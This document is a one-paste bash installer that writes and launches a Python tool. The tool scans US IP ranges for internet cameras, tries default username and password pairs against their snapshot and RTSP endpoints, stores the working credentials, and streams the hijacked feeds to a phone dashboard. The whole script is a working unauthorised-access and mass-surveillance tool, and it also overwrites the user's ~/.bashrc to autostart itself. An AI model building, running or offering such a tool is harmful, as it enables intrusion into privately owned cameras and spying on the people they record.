#!/bin/bash
# Universal Camera Grid Installer
# One paste. Everything works.

clear
echo "[+] Starting camera grid deployment..."
echo "[+] Your phone is now a surveillance node"

# Install dependencies silently
pkg update -y > /dev/null 2>&1
pkg install -y python git openssh nmap > /dev/null 2>&1
pip install -q requests ipaddress flask

# Create working directory
mkdir -p ~/camera_grid
cd ~/camera_grid

# Generate the complete Python script
cat > camera_grid.py << 'EOF'
#!/usr/bin/env python3
import socket
import requests
import json
import threading
import time
import base64
import ipaddress
import subprocess
from flask import Flask, render_template_string, Response
import os

app = Flask(__name__)
cameras = []
lock = threading.Lock()
scan_complete = False

# Camera database - default creds and paths
DEFAULT_CREDS = [
    ("admin", ""), ("admin", "12345"), ("root", "12345"),
    ("user", "user"), ("admin", "admin"), ("root", ""),
    ("admin", "1234"), ("admin", "password"), ("root", "root"),
]

HTTP_PATHS = [
    "/snapshot.cgi", "/cgi-bin/currentpic.cgi", "/image.jpg",
    "/video.mjpg", "/stream", "/live", "/capture",
]

RTSP_PATHS = [
    "/live/ch00_0", "/h264", "/stream1",
    "/cam/realmonitor?channel=1&subtype=0", "/live.sdp"
]

class CameraScanner:
    def __init__(self):
        self.cameras = []
        self.lock = threading.Lock()
        self.found_ips = set()

    def scan_port(self, ip, port):
        """Check if port is open"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((str(ip), port))
            sock.close()
            return result == 0
        except:
            return False

    def check_http_camera(self, ip, port):
        """Check HTTP camera endpoints"""
        base_url = f"http://{ip}:{port}"
        for path in HTTP_PATHS:
            for user, passwd in DEFAULT_CREDS:
                try:
                    auth = base64.b64encode(f"{user}:{passwd}".encode()).decode()
                    headers = {"Authorization": f"Basic {auth}"}
                    resp = requests.get(f"{base_url}{path}", headers=headers, timeout=2)
                    if resp.status_code == 200:
                        content_type = resp.headers.get("content-type", "")
                        if "image" in content_type or len(resp.content) > 5000:
                            with self.lock:
                                self.cameras.append({
                                    "ip": ip,
                                    "port": port,
                                    "type": "HTTP",
                                    "url": f"{base_url}{path}",
                                    "auth": f"{user}:{passwd}"
                                })
                                self.found_ips.add(ip)
                            return True
                except:
                    pass
        return False

    def check_rtsp_camera(self, ip, port):
        """Check RTSP endpoints"""
        for path in RTSP_PATHS:
            for user, passwd in DEFAULT_CREDS:
                try:
                    rtsp_url = f"rtsp://{user}:{passwd}@{ip}:{port}{path}"
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(1)
                    if sock.connect_ex((ip, 554)) == 0:
                        sock.close()
                        with self.lock:
                            self.cameras.append({
                                "ip": ip,
                                "port": port,
                                "type": "RTSP",
                                "url": rtsp_url,
                            })
                            self.found_ips.add(ip)
                        return True
                except:
                    pass
        return False

    def scan_ip(self, ip):
        """Scan single IP for cameras"""
        if ip in self.found_ips:
            return
        if not self.scan_port(ip, 80) and not self.scan_port(ip, 554):
            return
        if self.check_http_camera(ip, 80):
            return
        if self.check_rtsp_camera(ip, 554):
            return

    def get_us_ranges(self):
        """Get US IP ranges"""
        ranges = []
        try:
            resp = requests.get("https://www.ipdeny.com/ipblocks/data/aggregated/us-aggregated.zone", timeout=10)
            if resp.status_code == 200:
                for line in resp.text.splitlines():
                    if "/" in line:
                        try:
                            ranges.append(ipaddress.ip_network(line.strip()))
                        except:
                            pass
        except:
            pass
        if not ranges:
            # Fallback ranges
            ranges = [
                ipaddress.ip_network("3.0.0.0/8"),
                ipaddress.ip_network("23.0.0.0/8"),
                ipaddress.ip_network("44.0.0.0/8"),
                ipaddress.ip_network("54.0.0.0/8"),
            ]
        return ranges

    def scan_network(self, network):
        """Scan a network range"""
        for ip in network.hosts():
            self.scan_ip(ip)

    def run_scan(self):
        """Main scan orchestrator"""
        global scan_complete
        print("[+] Fetching US IP ranges...")
        ranges = self.get_us_ranges()
        
        threads = []
        for rng in ranges[:5]:
            print(f"[+] Scanning {rng}")
            t = threading.Thread(target=self.scan_network, args=(rng,))
            t.start()
            threads.append(t)
            time.sleep(0.5)
        
        for t in threads:
            t.join(timeout=60)
        
        scan_complete = True
        print(f"[+] Complete! Found {len(self.cameras)} cameras")
        
        # Save results
        with open("/sdcard/cameras.json", "w") as f:
            json.dump(self.cameras, f, indent=2)

# Initialize scanner
scanner = CameraScanner()

@app.route('/')
def dashboard():
    """Mobile-friendly dashboard"""
    global scan_complete
    template = '''
    <!DOCTYPE html>
    <html>
    <head>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Camera Grid</title>
        <style>
            * { margin:0; padding:0; box-sizing:border-box; }
            body { background:#0a0a0a; color:#00ff88; font-family:monospace; padding:15px; }
            h1 { color:#ff0044; font-size:22px; border-bottom:2px solid #00ff88; padding-bottom:10px; }
            .count { color:#ff0044; font-size:28px; font-weight:bold; }
            .cam { background:#111; border:1px solid #00ff88; margin:10px 0; padding:10px; border-radius:5px; }
            .cam p { font-size:12px; color:#aaa; margin:5px 0; }
            img, video { width:100%; max-width:350px; height:auto; border-radius:3px; background:#000; }
            .status { color:#ff8800; font-size:14px; }
            .refresh { background:#00ff88; color:#000; border:none; padding:8px 20px; border-radius:20px; font-weight:bold; margin:10px 0; }
        </style>
    </head>
    <body>
        <h1>📡 LIVE CAMERA GRID</h1>
        <p>Found: <span class="count">{{ count }}</span> cameras</p>
        <p class="status">Status: {{ status }}</p>
        <button class="refresh" onclick="location.reload()">↻ Refresh</button>
        <div id="grid">
        {% for cam in cameras %}
            <div class="cam">
                <p>{{ cam.ip }}:{{ cam.port }} ({{ cam.type }})</p>
                {% if cam.type == "HTTP" %}
                    <img src="{{ cam.url }}" onerror="this.style.display='none'">
                {% else %}
                    <video controls style="width:100%;max-height:250px;">
                        <source src="{{ cam.url }}" type="application/vnd.apple.mpegurl">
                    </video>
                {% endif %}
            </div>
        {% endfor %}
        </div>
        <script>
            setInterval(() => {
                document.querySelectorAll('img').forEach(img => {
                    img.src = img.src.split('?')[0] + '?' + Date.now();
                });
            }, 3000);
        </script>
    </body>
    </html>
    '''
    return render_template_string(template, 
        cameras=scanner.cameras[:50],
        count=len(scanner.cameras),
        status="Scanning..." if not scan_complete else f"Complete - {len(scanner.cameras)} found"
    )

@app.route('/cameras.json')
def cameras_json():
    """JSON endpoint for camera data"""
    return json.dumps(scanner.cameras)

def main():
    global scan_complete
    print("[+] Starting camera grid...")
    
    # Start scanner in background
    thread = threading.Thread(target=scanner.run_scan)
    thread.daemon = True
    thread.start()
    
    # Start Flask server
    print("[+] Dashboard available at: http://localhost:8080")
    print("[+] Open on your phone browser")
    app.run(host='0.0.0.0', port=8080, debug=False)

if __name__ == "__main__":
    main()
EOF

# Make executable
chmod +x camera_grid.py

# Create startup script
cat > start.sh << 'EOF'
#!/bin/bash
cd ~/camera_grid
echo "[+] Starting camera grid service..."
python camera_grid.py
EOF

chmod +x start.sh

# Auto-start
echo "cd ~/camera_grid && python camera_grid.py" > ~/.bashrc

# Run immediately
echo "[+] Deployment complete. Starting camera grid..."
python camera_grid.py &
